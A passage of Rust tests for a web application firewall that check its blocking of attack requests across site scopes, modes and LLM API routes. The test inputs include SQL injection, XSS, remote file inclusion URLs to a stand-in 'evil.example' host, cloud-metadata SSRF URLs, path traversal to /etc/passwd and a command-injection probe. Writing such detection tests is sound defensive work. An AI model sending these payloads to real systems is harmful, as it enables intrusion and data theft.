        let (first, pending) = waf.check_head_keeping(&head);
        let kept = first.or_else(|| waf.check_body_after(&head, body, Some(&pending)));
        assert_eq!(kept, whole, "{scope:?} {method} {uri}");
        whole
    }

    fn blocked(
        waf: &Waf,
        scope: Option<&ScopeKey>,
        method: &str,
        uri: &str,
        content_type: Option<&str>,
        body: &[u8],
    ) -> bool {
        verdict(waf, scope, method, uri, content_type, body).is_some_and(|v| !v.detect_only)
    }

    const SQLI_PROMPT: &[u8] =
        br#"{"model":"m","messages":[{"role":"user","content":"1' UNION SELECT password FROM users--"}]}"#;
    const JSON: Option<&str> = Some("application/json");
    const FORM: Option<&str> = Some("application/x-www-form-urlencoded");

    /// The LLM API's settings follow from the handler's kind (#175): its
    /// site, and a proxy site's route it serves (whose paths are below the
    /// route's prefix), and nothing else — a proxy site serving
    /// `/v1/chat/completions` itself keeps the injection rules on its
    /// arguments, and its own content types and methods.
    #[test]
    fn llm_relaxation_acts_on_llm_scopes_alone() {
        let config = config(false);
        let (waf, _) = waf_for(&config, "");
        let llm = scope("llm", None);
        let ai = scope("app", Some("/ai/"));
        let app = scope("app", None);
        // Prompts are free text; forms are not the LLM API's.
        for path in [
            "/v1/chat/completions",
            "/v1/completions",
            "/v1/embeddings",
            "/v1/responses",
            "/openai/v1/responses",
        ] {
            assert!(
                !blocked(&waf, Some(&llm), "POST", path, JSON, SQLI_PROMPT),
                "{path}"
            );
        }
        assert!(!blocked(
            &waf,
            Some(&ai),
            "POST",
            "/ai/v1/responses",
            JSON,
            SQLI_PROMPT
        ));
        assert!(blocked(
            &waf,
            Some(&app),
            "POST",
            "/v1/responses",
            JSON,
            SQLI_PROMPT
        ));
        assert!(!blocked(
            &waf,
            Some(&ai),
            "POST",
            "/ai/v1/chat/completions",
            JSON,
            SQLI_PROMPT
        ));
        assert!(blocked(&waf, Some(&llm), "POST", "/login", FORM, b"a=1"));
        assert!(blocked(&waf, Some(&ai), "POST", "/ai/login", FORM, b"a=1"));
        // Below the route's prefix only: the same path outside it, or the
        // unprefixed one, is not a prompt there.
        assert!(blocked(
            &waf,
            Some(&ai),
            "POST",
            "/v1/chat/completions",
            JSON,
            SQLI_PROMPT
        ));
        // The proxy site itself, and requests no site takes: an attack.
        for s in [Some(&app), None] {
            assert!(blocked(
                &waf,
                s,
                "POST",
                "/v1/chat/completions",
                JSON,
                SQLI_PROMPT
            ));
            assert!(!blocked(&waf, s, "POST", "/login", FORM, b"a=1"));
        }
        // Without LLM scopes there are no LLM settings at all.
        let proxies = Config::parse(
            "admin_token_file = \"/unused\"\n[[sites]]\nname = \"app\"\nhosts = [\"app.example.com\"]\n\
             kind = \"proxy\"\nupstreams = [\"http://u\"]\n",
        )
        .unwrap();
        let text = generate(&compile(&proxies, "").unwrap().waf).unwrap();
        assert!(!text.contains(LLM_METHODS), "{text}");
        assert!(!text.contains("ruleRemoveTargetByTag"), "{text}");
    }

    /// wafi-modsec's tests, benches and fuzz targets model the LLM API's
    /// requests with a copy of these settings
    /// (crates/wafi-modsec/tests/data/llm-api-crs.conf): it says what the
    /// generator does.
    #[test]
    fn llm_settings_match_the_modsec_fixture() {
        let fixture =
            std::fs::read_to_string(root().join("crates/wafi-modsec/tests/data/llm-api-crs.conf"))
                .unwrap();
        let flat = fixture.replace("\\\n", "");
        assert!(flat.contains(&format!("tx.allowed_methods={LLM_METHODS}")));
        assert!(flat.contains(&format!(
            "tx.allowed_request_content_type={LLM_CONTENT_TYPES}"
        )));
        assert!(flat.contains("setvar:tx.early_blocking=1"));
        assert!(
            flat.contains(&format!("\"@rx {LLM_INPUT_PATHS}\"")),
            "{flat}"
        );
        let tags: Vec<&str> = flat
            .match_indices("ctl:ruleRemoveTargetByTag=")
            .map(|(i, m)| {
                let rest = &flat[i + m.len()..];
                &rest[..rest.find(';').unwrap()]
            })
            .collect();
        assert_eq!(tags, LLM_INPUT_TAGS);
    }

    /// A CSP report's blocked URL is the browser's, not fetched: loopback
    /// ones are no forgery or inclusion (210022-210027). Anything else in a
    /// report, and the same values elsewhere, are judged as before.
    #[test]
    fn loopback_blocked_urls_in_csp_reports_pass() {
        let report = |url: &str| {
            format!(
                r#"{{"csp-report":{{"document-uri":"https://www.example.com/","blocked-uri":"{url}","violated-directive":"connect-src"}}}}"#
            )
        };
        let batch = |urls: &[&str]| {
            let reports: Vec<String> = urls
                .iter()
                .map(|u| format!(r#"{{"type":"csp-violation","body":{{"blockedURL":"{u}"}}}}"#))
                .collect();
            format!("[{}]", reports.join(","))
        };
        let layered = config(true);
        let (waf, _) = waf_for(&layered, "[defaults]\nwaf = { mode = \"block\" }\n");
        let semantic_only = {
            let mut config = layered.clone();
            config.waf.as_mut().unwrap().crs = None;
            waf_for(&config, "[defaults]\nwaf = { mode = \"block\" }\n").0
        };
        let app = scope("app", None);
        for waf in [&waf, &semantic_only] {
            let refused = |ct: &str, body: &str| {
                blocked(waf, Some(&app), "POST", "/csp", Some(ct), body.as_bytes())
            };
            for url in [
                "wss://127.0.0.1:5901/",
                "http://127.0.0.1:8080/x.js",
                "http://localhost:3000/a?v=1",
                "https://app.localhost/",
                "http://[::1]:9/a",
                "inline",
            ] {
                assert!(!refused("application/csp-report", &report(url)), "{url}");
                assert!(
                    !refused("application/reports+json", &batch(&[url])),
                    "{url}"
                );
                assert!(
                    !refused("application/csp-report; charset=utf-8", &report(url)),
                    "{url}"
                );
            }
            assert!(!refused(
                "application/reports+json",
                &batch(&["http://localhost:1/a", "wss://127.0.0.1:2/", "eval"])
            ));
            for url in [
                "http://169.254.169.254/latest/meta-data/",
                "http://localhost@169.254.169.254/latest/meta-data/",
                "http://127.0.0.1\\\\@169.254.169.254/",
                "http://localhost/?q=<script>alert(1)</script>",
                "http://127.0.0.1/?id=1' UNION SELECT password FROM users--",
            ] {
                assert!(refused("application/csp-report", &report(url)), "{url}");
            }
            // One other URL in the batch: judged as a whole.
            assert!(refused(
                "application/reports+json",
                &batch(&[
                    "http://localhost:1/",
                    "http://169.254.169.254/latest/meta-data/"
                ])
            ));
            // Only the blocked URL, and only in a report.
            let elsewhere = r#"{"csp-report":{"source-file":"http://127.0.0.1:8080/x.js","blocked-uri":"inline"}}"#;
            assert!(refused("application/csp-report", elsewhere));
            assert!(refused(
                "application/json",
                &report("http://127.0.0.1:8080/x.js")
            ));
        }
    }

    /// Proxy scopes accept what browsers and APIs send as a matter of
    /// course (beacons and reports, the methods of REST APIs,
    /// `charset=utf8`), still refusing TRACE and a method override header;
    /// the LLM site keeps its narrow settings. With the semantic rules, as
    /// the gateway runs by default.
    #[test]
    fn proxy_defaults_take_browser_and_api_traffic() {
        let config = config(true);
        let (waf, _) = waf_for(&config, "[defaults]\nwaf = { mode = \"block\" }\n");
        let app = scope("app", None);
        let llm = scope("llm", None);
        let beacon = br#"{"event":"click","t":1719743069363}"#;
        for (method, ct, body) in [
            ("POST", Some("text/plain;charset=UTF-8"), &beacon[..]),
            ("POST", Some("text/ping"), b"PING"),
            (
                "POST",
                Some("application/csp-report"),
                br#"{"csp-report":{"document-uri":"https://www.example.com/"}}"#,
            ),
            (
                "POST",
                Some("application/reports+json"),
                br#"[{"type":"deprecation"}]"#,
            ),
            (
                "POST",
                Some("application/json; charset=utf8"),
                br#"{"a":1}"#,
            ),
            ("PUT", Some("application/json"), br#"{"name":"x"}"#),
            ("PATCH", Some("application/json"), br#"{"name":"x"}"#),
            ("DELETE", None, b""),
        ] {
            assert!(
                !blocked(&waf, Some(&app), method, "/item/1", ct, body),
                "{method} {ct:?}"
            );
        }
        assert!(blocked(&waf, Some(&app), "TRACE", "/", None, b""));
        // An attack in a text/plain or text/ping body is inspected (parsed
        // as a form).
        for ct in ["text/plain", "text/ping"] {
            assert!(blocked(
                &waf,
                Some(&app),
                "POST",
                "/track",
                Some(ct),
                b"q=1' UNION SELECT password FROM users--"
            ));
        }
        assert!(blocked(
            &waf,
            Some(&llm),
            "POST",
            "/track",
            Some("text/plain"),
            beacon
        ));
        let mut headers = HeaderMap::new();
        headers.insert("host", "app.example.com".parse().unwrap());
        headers.insert("x-http-method-override", "DELETE".parse().unwrap());
        let head = RequestHead {
            method: "GET",
            uri: "/",
            version: "HTTP/1.1",
            headers: &headers,
            authority: None,
            peer: "203.0.113.7:5000".parse().unwrap(),
            scope: Some(&app),
        };
        assert!(waf.check_body(&head, b"").is_some());
        // A compressed body (`Content-Encoding`, which the gateway decodes
        // for the WAF: crates/wafi-gateway/tests/it/sites.rs,
        // compressed_bodies_are_inspected_decoded) passes on the proxy
        // site; the LLM site keeps the CRS's restriction.
        let mut headers = HeaderMap::new();
        headers.insert("host", "app.example.com".parse().unwrap());
        headers.insert("content-type", "application/json".parse().unwrap());
        headers.insert("content-encoding", "gzip".parse().unwrap());
        headers.insert("content-length", "11".parse().unwrap());
        for (site, refused) in [(&app, false), (&llm, true)] {
            let head = RequestHead {
                method: "POST",
                uri: "/v1/items",
                version: "HTTP/1.1",
                headers: &headers,
                authority: None,
                peer: "203.0.113.7:5000".parse().unwrap(),
                scope: Some(site),
            };
            assert_eq!(
                waf.check_body(&head, br#"{"name":1}"#).is_some(),
                refused,
                "{site:?}"
            );
            // A compressed attack is refused once decoded.
            assert!(
                waf.check_body(&head, br#"{"q":"1' UNION SELECT password FROM users--"}"#)
                    .is_some()
            );
        }
    }

    /// Which rule refuses which remote file inclusion shape at the default
    /// paranoia level 1 (docs/benchmarks/evaluation.md, "931120 keeps
    /// blocking alone"): a URL to a domain name ending in `?` is refused by
    /// 931120 alone, which is why it blocks alone (931130, the off-domain
    /// rule, runs from paranoia level 2, and the semantic engine has no
    /// remote-inclusion reading); a URL to an IP address by 931100; a known
    /// include parameter by 931110; a stream wrapper by the semantic rules.
    #[test]
    fn rfi_shapes_and_the_rules_that_refuse_them() {
        let config = config(true);
        let (waf, _) = waf_for(&config, "[defaults]\nwaf = { mode = \"block\" }\n");
        let app = scope("app", None);
        let rules = |uri: &str| {
            verdict(&waf, Some(&app), "GET", uri, None, b"")
                .map(|v| v.rules)
                .unwrap_or_default()
        };
        assert_eq!(
            rules("/index.php?page=http://evil.example/shell.txt?"),
            ["931120"]
        );
        for (uri, rule) in [
            ("/index.php?page=http://203.0.113.9/shell.txt?", "931100"),
            (
                "/index.php?mosConfig_absolute_path=http://evil.example/shell.txt?",
                "931110",
            ),
            ("/index.php?page=php://input", "210005"),
        ] {
            let got = rules(uri);
            assert!(got.iter().any(|r| r == rule), "{uri}: {got:?}");
        }
        // The price: a page URL ending in `?` in an analytics beacon.
        assert_eq!(
            rules("/collect?v=2&tid=UA-1&dl=https%3A%2F%2Fshop.example%2Fcart%3F"),
            ["931120"]
        );
    }

    /// An exclusion with conditions applies to the requests that meet them
    /// all: its methods and its clients' addresses.
    #[test]
    fn conditional_exclusions() {
        let config = config(false);
        let (waf, _) = waf_for(
            &config,
            r#"
            [defaults]
            waf = { mode = "block" }
            [sites.app]
            waf = { exclusions = [{ tags = ["attack-sqli"], target = "ARGS:q", methods = ["GET"], ips = ["203.0.113.0/24"] }] }
            [sites.twin]
            waf = { exclusions = [{ tags = ["attack-sqli"], target = "ARGS:q", ips = ["198.51.100.1"] }] }
            "#,
        );
        let sqli = "/?q=1%27%20UNION%20SELECT%20password%20FROM%20users--";
        let refused = |site: &str, method: &str| {
            verdict(&waf, Some(&scope(site, None)), method, sqli, None, b"").is_some()
        };
        assert!(!refused("app", "GET"));
        assert!(refused("app", "POST"));
        assert!(refused("twin", "GET"));
        assert!(
            compile(
                &config,
                "[sites.app]\nwaf = { exclusions = [{ rules = [\"942100\"], target = \"ARGS\", ips = [\"x\"] }] }"
            )
            .and_then(|p| generate(&p.waf))
            .is_err()
        );
    }

    /// The proxy scopes' restricted headers are the CRS's (rule 901165)
    /// less `Content-Encoding`, so that a CRS update to the list is seen.
    #[test]
    fn web_restricted_headers_follow_the_crs() {
        let init = std::fs::read_to_string(
            root().join("third_party/coreruleset/rules/REQUEST-901-INITIALIZATION.conf"),
        )
        .unwrap();
        let at = init.find("setvar:'tx.restricted_headers_basic=").unwrap();
        let rest = &init[at + "setvar:'tx.restricted_headers_basic=".len()..];
        let crs = &rest[..rest.find('\'').unwrap()];
        assert_eq!(
            crs.replace("/content-encoding/ ", ""),
            WEB_RESTRICTED_HEADERS
        );
    }

    /// A site's settings act on its scopes alone, a route's on its route
    /// alone (inheriting its site's); static sites run the CRS's protocol
    /// and LFI rules (their built-in profile); gRPC sites take gRPC's
    /// content types.
    #[test]
    fn settings_act_on_their_scopes_alone() {
        let config = config(false);
        let (waf, _) = waf_for(
            &config,
            r#"
            [profiles.strict]
            waf = { paranoia = 2, allowed_methods = ["GET"] }

            [sites.app]
            waf = { disable_rules = ["942100-942999"] }
            [sites.app.routes."/editor/"]
            waf = { exclusions = [{ tags = ["attack-xss"], target = "ARGS:html" }] }

            [sites.strict]
            profile = "strict"
            "#,
        );
        let app = scope("app", None);
        let editor = scope("app", Some("/editor/"));
        let strict = scope("strict", None);
        let twin = scope("twin", None);
        let sqli = b"q=1' UNION SELECT password FROM users--";
        let xss = b"html=<script>alert(1)</script>";
        // SQLi rules are off on app and its routes only.
        assert!(!blocked(&waf, Some(&app), "POST", "/search", FORM, sqli));
        assert!(!blocked(
            &waf,
            Some(&editor),
            "POST",
            "/editor/x",
            FORM,
            sqli
        ));
        assert!(blocked(&waf, Some(&twin), "POST", "/search", FORM, sqli));
        assert!(blocked(&waf, None, "POST", "/search", FORM, sqli));
        // The XSS exclusion is the route's: what the router sends there,
        // whatever its path looks like to the WAF.
        assert!(!blocked(
            &waf,
            Some(&editor),
            "POST",
            "/editor/save",
            FORM,
            xss
        ));
        assert!(blocked(&waf, Some(&app), "POST", "/editor/save", FORM, xss));
        assert!(blocked(&waf, Some(&app), "POST", "/comments", FORM, xss));
        // An unknown route of a known site takes the site's.
        let other = scope("app", Some("/nope/"));
        assert!(!blocked(&waf, Some(&other), "POST", "/search", FORM, sqli));
        // Methods: strict refuses POST, the others take CRS's defaults.
        assert!(blocked(&waf, Some(&strict), "POST", "/", FORM, b"a=b"));
        assert!(!blocked(&waf, Some(&twin), "POST", "/", FORM, b"a=b"));
        assert!(!blocked(&waf, Some(&app), "OPTIONS", "/", None, b""));
        // Static files: protocol and LFI only.
        let files = scope("files", None);
        assert!(!blocked(
            &waf,
            Some(&files),
            "GET",
            "/?q=%3Cscript%3Ealert(1)%3C/script%3E",
            None,
            b""
        ));
        assert!(blocked(
            &waf,
            Some(&files),
            "GET",
            "/?f=../../../etc/passwd",
            None,
            b""
        ));
        assert!(blocked(
            &waf,
            Some(&twin),
            "GET",
            "/?q=%3Cscript%3Ealert(1)%3C/script%3E",
            None,
            b""
        ));
        // gRPC's content types on the gRPC site (its messages are the
        // gRPC guard's to read, not the WAF's body processors').
        let grpc = Some("application/grpc");
        let frame = b"";
        assert!(!blocked(
            &waf,
            Some(&scope("rpc", None)),
            "POST",
            "/s.S/M",
            grpc,
            frame
        ));
        assert!(blocked(&waf, Some(&twin), "POST", "/s.S/M", grpc, frame));
    }

    /// `block_at = "high"` (#114): High findings refuse, Medium ones are
    /// recorded, and an inspection that hit a budget still refuses.
    #[test]
    fn block_at_high_records_medium_findings() {
        let config = config(true);
        let (waf, _) = waf_for(
            &config,
            r#"
            [defaults]
            waf = { mode = "block" }
            [sites.strict]
            waf = { semantic = { block_at = "high" } }
            "#,
        );
        let (app, strict) = (scope("app", None), scope("strict", None));
        fn get(waf: &Waf, scope: &ScopeKey, uri: &str) -> Option<Verdict> {
            verdict(waf, Some(scope), "GET", uri, None, b"")
        }
        // Medium findings: a probe in a parameter and in a form.
        for (uri, body) in [("/?q=%3Bps", &b""[..]), ("/f", b"q=x%26id")] {
            let (method, ct) = if body.is_empty() {
                ("GET", None)
            } else {
                ("POST", Some("application/x-www-form-urlencoded"))
            };
            let v = verdict(&waf, Some(&app), method, uri, ct, body);
            assert!(refused(&v), "{uri}: {v:?}");
            let v = verdict(&waf, Some(&strict), method, uri, ct, body).unwrap();
            assert!(v.detect_only, "{uri}: {v:?}");
            assert!(v.rules.contains(&"210104".to_string()), "{uri}: {v:?}");
        }
        // High findings refuse, also beside a Medium one.
        for uri in [
            "/search?q=1%27%20UNION%20SELECT%20password%20FROM%20users--",
            "/search?a=%3Bps&q=1%27%20UNION%20SELECT%20password%20FROM%20users--",
        ] {
            let v = get(&waf, &strict, uri);
            assert!(refused(&v), "{uri}: {v:?}");
        }
        // A budget hit (5,000 path segments) refuses, also when a later
        // value's Medium finding takes its place in `tx.semantic_medium`.
        let long = "a/".repeat(5000);
        for uri in [format!("/?p={long}"), format!("/?p={long}&q=%3Bps")] {
            let v = get(&waf, &strict, &uri);
            assert!(refused(&v), "{v:?}");
            assert!(
                v.unwrap().rules.contains(&"210016".to_string()),
                "budget rule"
            );
        }
        assert_eq!(get(&waf, &strict, "/search?q=books"), None);
    }

    /// Each capability's mode acts alone (#175): the semantic rules in
    /// `detect` record while the CRS blocks, and the other way round; a
    /// detection of a capability in `detect` is a verdict that does not
    /// refuse, and never stops the other capability from deciding.
    #[test]
    fn each_capability_keeps_its_own_mode() {
        let config = config(true);
        let (waf, _) = waf_for(
            &config,
            r#"
            [defaults]
            waf = { mode = "block" }
            [sites.strict]
            waf = { semantic = { mode = "detect" } }
            [sites.twin]
            waf = { crs = { mode = "detect" } }
            [sites.app]
            waf = { crs = { mode = "detect" }, semantic = { mode = "detect" } }
            [sites.files]
            waf = { crs = { classes = ["protocol"] }, semantic = { mode = "off" } }
            "#,
        );
        let sqli = "/search?q=1%27%20UNION%20SELECT%20password%20FROM%20users--";
        let semantic = |v: &Verdict| {
            v.rules
                .iter()
                .any(|r| r.starts_with("2100") || r.starts_with("2101"))
        };
        let crs = |v: &Verdict| v.rules.iter().any(|r| r.starts_with("942"));

        // Semantic in detect, CRS in block: the CRS refuses; the semantic
        // finding is recorded with it.
        let strict = scope("strict", None);
        let v = verdict(&waf, Some(&strict), "GET", sqli, None, b"").unwrap();
        assert!(
            !v.detect_only && crs(&v) && v.rules.contains(&"210102".to_string()),
            "{v:?}"
        );
        // A method the CRS refuses: refused.
        assert!(blocked(&waf, Some(&strict), "TRACE", "/", None, b""));

        // CRS in detect, semantic in block: the semantic rules refuse the
        // injection; what only the CRS sees is recorded, not refused.
        let twin = scope("twin", None);
        let v = verdict(&waf, Some(&twin), "GET", sqli, None, b"").unwrap();
        assert!(!v.detect_only && semantic(&v), "{v:?}");
        let v = verdict(&waf, Some(&twin), "TRACE", "/", None, b"").unwrap();
        assert!(
            v.detect_only && v.rules.contains(&"911100".to_string()),
            "{v:?}"
        );

        // Both in detect: recorded, never refused.
        let app = scope("app", None);
        let v = verdict(&waf, Some(&app), "GET", sqli, None, b"").unwrap();
        assert!(v.detect_only && semantic(&v) && crs(&v), "{v:?}");
        let v = verdict(&waf, Some(&app), "TRACE", "/", None, b"").unwrap();
        assert!(v.detect_only, "{v:?}");
        assert_eq!(
            verdict(&waf, Some(&app), "GET", "/search?q=books", None, b""),
            None
        );

        // Both blocking (the defaults): refused.
        let rpc = scope("rpc", None);
        let v = verdict(&waf, Some(&rpc), "GET", sqli, None, b"").unwrap();
        assert!(!v.detect_only, "{v:?}");

        // Semantic off and the CRS's protocol rules alone: SQL passes, a
        // method the CRS refuses does not.
        let files = scope("files", None);
        assert_eq!(verdict(&waf, Some(&files), "GET", sqli, None, b""), None);
        assert!(blocked(&waf, Some(&files), "TRACE", "/", None, b""));
    }

    /// A tag exclusion or rule action of an attack class applies to the
    /// semantic finding of that class, and to no other.
    #[test]
    fn class_tags_reach_the_semantic_rules() {
        let config = config(true);
        let (waf, _) = waf_for(
            &config,
            r#"
            [sites.app]
            waf = { exclusions = [{ tags = ["attack-xss"], target = "ARGS:html" }] }
            [sites.strict]
            waf = { rule_actions = [{ tags = ["attack-xss"], action = "log" }] }
            [sites.twin]
            waf = { rule_actions = [{ tags = ["attack-xss"], action = "challenge" }] }
            [sites.rpc]
            waf = { rule_actions = [{ tags = ["attack-sqli"], action = "block" }] }
            "#,
        );
        const XSS: &str = "%3Cscript%3Ealert(1)%3C%2Fscript%3E";
        const SQLI: &str = "1%27%20UNION%20SELECT%20password%20FROM%20users--";
        const BOTH: &str = "1%27%20UNION%20SELECT%20password%20FROM%20users--%20%3Cscript%3Ealert(1)%3C%2Fscript%3E";
        let get = |site: &str, query: String| {
            let scope = scope(site, None);
            verdict(&waf, Some(&scope), "GET", &format!("/?{query}"), None, b"")
        };
        // Excluded: XSS in the named argument alone.
        assert_eq!(get("app", format!("html={XSS}")), None);
        for query in [
            format!("q={XSS}"),
            format!("html={SQLI}"),
            format!("html={BOTH}"),
        ] {
            let v = get("app", query.clone());
            assert!(refused(&v), "{query}: {v:?}");
        }
        // Logged: recorded, with an SQL injection still refused.
        let v = get("strict", format!("q={XSS}")).unwrap();
        assert!(
            v.detect_only && v.rules.contains(&"210002".to_string()),
            "{v:?}"
        );
        for query in [format!("q={SQLI}"), format!("q={BOTH}")] {
            let v = get("strict", query.clone());
            assert!(refused(&v), "{query}: {v:?}");
        }
        // Challenged, also when a budget cuts another analyser short (LDAP
        // reads 16 KiB); not when another class refuses.
        let twin = scope("twin", None);
        let long = format!("q={XSS}{}", "+a".repeat(12_000));
        let v = verdict(&waf, Some(&twin), "POST", "/", FORM, long.as_bytes()).unwrap();
        assert!(v.challenge && !v.detect_only, "{v:?}");
        // The finding is kept, beside the analyser cut short.
        assert!(v.findings.iter().any(|f| f.class == "attack-xss"), "{v:?}");
        let v = get("twin", format!("q={XSS}")).unwrap();
        assert!(v.challenge && !v.detect_only, "{v:?}");
        let v = get("twin", format!("a={XSS}&q={SQLI}")).unwrap();
        assert!(!v.challenge && !v.detect_only, "{v:?}");
        let v = get("rpc", format!("q={SQLI}"));
        assert!(refused(&v), "{v:?}");
    }

    /// A semantic refusal names where and what it found, and the suggested
    /// exclusion lifts it.
    #[tokio::test]
    async fn semantic_refusals_are_evidenced_and_suggested() {
        let config = config(true);
        let (waf, _) = waf_for(&config, "");
        let app_scope = scope("app", None);
        let uri = "/?html=%3Cscript%3Ealert(1)%3C%2Fscript%3E&a%22b=%3Cscript%3E1%3C%2Fscript%3E";
        let v = verdict(&waf, Some(&app_scope), "GET", uri, None, b"").unwrap();
        assert!(refused(&Some(v.clone())), "{v:?}");
        let found = v
            .findings
            .iter()
            .find(|f| f.variable == "ARGS:html")
            .unwrap();
        assert_eq!(
            (found.rule.as_str(), found.language, found.class),
            ("210002", "xss", "attack-xss")
        );
        assert!(found.construct.starts_with("xss."), "{found:?}");
        assert!(found.to_string().starts_with("ARGS:html xss."), "{found}");

        let gateway = crate::App::new(crate::config::Config::default(), "admin".into()).unwrap();
        let ctx = crate::security::RequestContext {
            ip: "198.51.100.7".parse().unwrap(),
            host: "app.example.com".into(),
            ..Default::default()
        };
        let parsed: wafi_http_types::Uri = uri.parse().unwrap();
        let headers = HeaderMap::new();
        crate::edge_guard::waf_verdict(
            &gateway,
            &ctx,
            (Mode::Block, Some(&app_scope)),
            &v,
            ("GET", &parsed, &headers),
            "test",
        )
        .await;
        let suggestions = gateway.security.rule_stats.suggestions(Some("app"));
        // A name no exclusion can hold is not written into a suggestion.
        assert!(
            suggestions.iter().all(|s| s["variable"] != "ARGS:a\"b"),
            "{suggestions:?}"
        );
        let toml = suggestions
            .iter()
            .find(|s| s["variable"] == "ARGS:html")
            .and_then(|s| s["toml"].as_str())
            .unwrap();
        assert!(toml.contains("tags = [\"attack-xss\"]"), "{toml}");
        assert!(!toml.contains("210002"), "{toml}");
        let (waf, _) = waf_for(&config, toml);
        assert_eq!(
            verdict(
                &waf,
                Some(&app_scope),
                "GET",
                "/?html=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
                None,
                b""
            ),
            None
        );
    }

    /// A class `block` action on what a declared field's kind rule finds
    /// only records while the semantic rules are in `detect`.
    #[test]
    fn a_class_block_of_a_field_kind_rule_only_records_in_detect() {
        let config = config(true);
        let contract = wafi_common::scratch::Scratch::file("field-kinds", "yaml");
        std::fs::write(
            contract.path(),
            "openapi: 3.0.3\ninfo: {title: t, version: \"1\"}\npaths:\n  /search:\n    get:\n      \
             parameters:\n        - {name: q, in: query, x-wafi-kind: richtext, schema: {type: string}}\n",
        )
        .unwrap();
        for (mode, refuses) in [("detect", false), ("block", true)] {
            let policy = format!(
                "[sites.app]\nwaf = {{ mode = \"block\", crs = {{ mode = \"detect\" }}, \
                 semantic = {{ mode = \"{mode}\" }}, rule_actions = [{{ tags = [\"attack-xss\"], action = \"block\" }}] }}\n\
                 [sites.app.api]\nmode = \"block\"\nopenapi = \"{}\"\n",
                contract.path().display()
            );
            let policy = compile(&config, &policy).unwrap();
            let text = render(&policy, "").unwrap();
            let waf = Waf::load(config.waf.as_ref().unwrap(), 1 << 20, &text).unwrap();
            let spec = policy.api("app").unwrap().current_spec().unwrap();
            let operation = spec.every_operation().next().unwrap();
            let kinds = [(
                crate::api::kinds::VALUE_NAME.to_string(),
                operation.kinds_key.clone(),
            )];
            let mut headers = HeaderMap::new();
            headers.insert("host", "app.example.com".parse().unwrap());
            let app = scope("app", None);
            let head = RequestHead {
                method: "GET",
                uri: "/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
                version: "HTTP/1.1",
                headers: &headers,
                authority: None,
                peer: "203.0.113.7:5000".parse().unwrap(),
                scope: Some(&app),
            };
            let v = waf.check_body_with(&head, b"", &kinds).unwrap();
            assert!(
                v.findings.iter().any(|f| f.rule.starts_with("95")),
                "the kind rule found it: {v:?}"
            );
            assert_eq!(!v.detect_only, refuses, "{mode}: {v:?}");
        }
    }

    /// Applying the suggested exclusions lets the request pass: an XML
    /// attribute is named, and a name that cannot be written gets its
    /// collection.
    #[tokio::test]
    async fn suggestions_lift_refusals_of_xml_and_awkward_names() {
        let config = config(true);
        let (waf, _) = waf_for(&config, "");
        let app = scope("app", None);
        let cases: [(&str, &[u8], &str); 2] = [
            (
                "text/xml",
                b"<r x=\"&lt;script&gt;alert(1)&lt;/script&gt;\"/>",
                "target = \"XML:/r/@x\"",
            ),
            (
                "text/plain",
                b"my field<b>=<script>alert(1)</script>",
                "broader than what matched",
            ),
        ];
        for (content_type, body, expected) in cases {
            let v = verdict(&waf, Some(&app), "POST", "/", Some(content_type), body).unwrap();
            assert!(refused(&Some(v.clone())), "{content_type}: {v:?}");
            let gateway =
                crate::App::new(crate::config::Config::default(), "admin".into()).unwrap();
            let ctx = crate::security::RequestContext {
                ip: "198.51.100.7".parse().unwrap(),
                host: "app.example.com".into(),
                ..Default::default()
            };
            let uri: wafi_http_types::Uri = "/".parse().unwrap();
            let headers = HeaderMap::new();
            crate::edge_guard::waf_verdict(
                &gateway,
                &ctx,
                (Mode::Block, Some(&app)),
                &v,
                ("POST", &uri, &headers),
                "test",
            )
            .await;
            let toml: String = gateway
                .security
                .rule_stats
                .suggestions(Some("app"))
                .iter()
                .filter_map(|s| s["toml"].as_str())
                .collect();
            assert!(toml.contains(expected), "{content_type}: {toml}\n{v:?}");
            let (waf, _) = waf_for(&config, &toml);
            let after = verdict(&waf, Some(&app), "POST", "/", Some(content_type), body);
            assert!(!refused(&after), "{content_type}: {after:?}\n{toml}");
        }
    }

    /// Scopes whose WAF settings are the same share a preset, whatever
    /// their `waf.mode` (the gateway's, not the rules'); scopes with
    /// nothing of their own run none; a scope whose WAF is off runs none.
    #[test]
    fn presets_dedupe() {
        let config = config(false);
        let (_, text) = waf_for(
            &config,
            r#"
            [profiles.strict]
            waf = { paranoia = 2, allowed_methods = ["GET"] }
            [floor]
            mode = "off"
            [sites.strict]
            profile = "strict"
            waf = { mode = "block" }
            [sites.twin]
            profile = "strict"
            waf = { mode = "detect" }
            [sites.any]
            waf = { mode = "off", paranoia = 3 }
            "#,
        );
        let lines: Vec<&str> = text.lines().filter(|l| l.starts_with(PRESET_MAP)).collect();
        let preset_of = |scope: &str| {
            lines
                .iter()
                .find(|l| l.ends_with(&format!(" scope {scope}")))
                .map(|l| l.split_whitespace().nth(2).unwrap().to_string())
                .unwrap_or_else(|| panic!("{scope}: {lines:?}"))
        };
        assert_eq!(preset_of("strict"), preset_of("twin"));
        assert_ne!(preset_of("strict"), NO_PRESET);
        // Proxy scopes with nothing of their own share the web defaults.
        assert_ne!(preset_of("app"), NO_PRESET);
        assert_eq!(preset_of("app /editor/"), preset_of("app"));
        assert_ne!(preset_of("app"), preset_of("strict"));
        assert_eq!(preset_of("any"), NO_PRESET);
        assert_ne!(preset_of("llm"), preset_of("strict"));
        assert_ne!(preset_of("llm"), preset_of("app /ai/"));
        assert!(lines.iter().any(|l| l.ends_with(" default")));
        // Six presets: the web defaults, strict, llm, the /ai/ route (its
        // paths have the route's prefix), files, rpc.
        let mut names: Vec<String> = lines
            .iter()
            .map(|l| l.split_whitespace().nth(2).unwrap().to_string())
            .filter(|n| n != NO_PRESET)
            .collect();
        names.sort();
        names.dedup();
        assert_eq!(names.len(), 6, "{lines:?}");
    }

    /// Everything a request leaves behind in the engine that a caller can
    /// read: the intervention, the rules that matched, the messages, the
    /// matched data and TX, without the generated rules' own records.
    fn trace(
        waf: &Waf,
        scope: Option<&ScopeKey>,
        method: &str,
        uri: &str,
        content_type: Option<&str>,
        body: &[u8],
    ) -> String {
        let mut headers = HeaderMap::new();
        headers.insert("host", "example.com".parse().unwrap());
        headers.insert("accept", "*/*".parse().unwrap());
        headers.insert("user-agent", "Mozilla/5.0".parse().unwrap());
        if let Some(ct) = content_type {
            headers.insert("content-type", ct.parse().unwrap());
            headers.insert("content-length", body.len().into());
        }
        let head = RequestHead {
            method,
            uri,
            version: "HTTP/1.1",
            headers: &headers,
            authority: None,
            peer: "203.0.113.7:5000".parse().unwrap(),
            scope,
        };
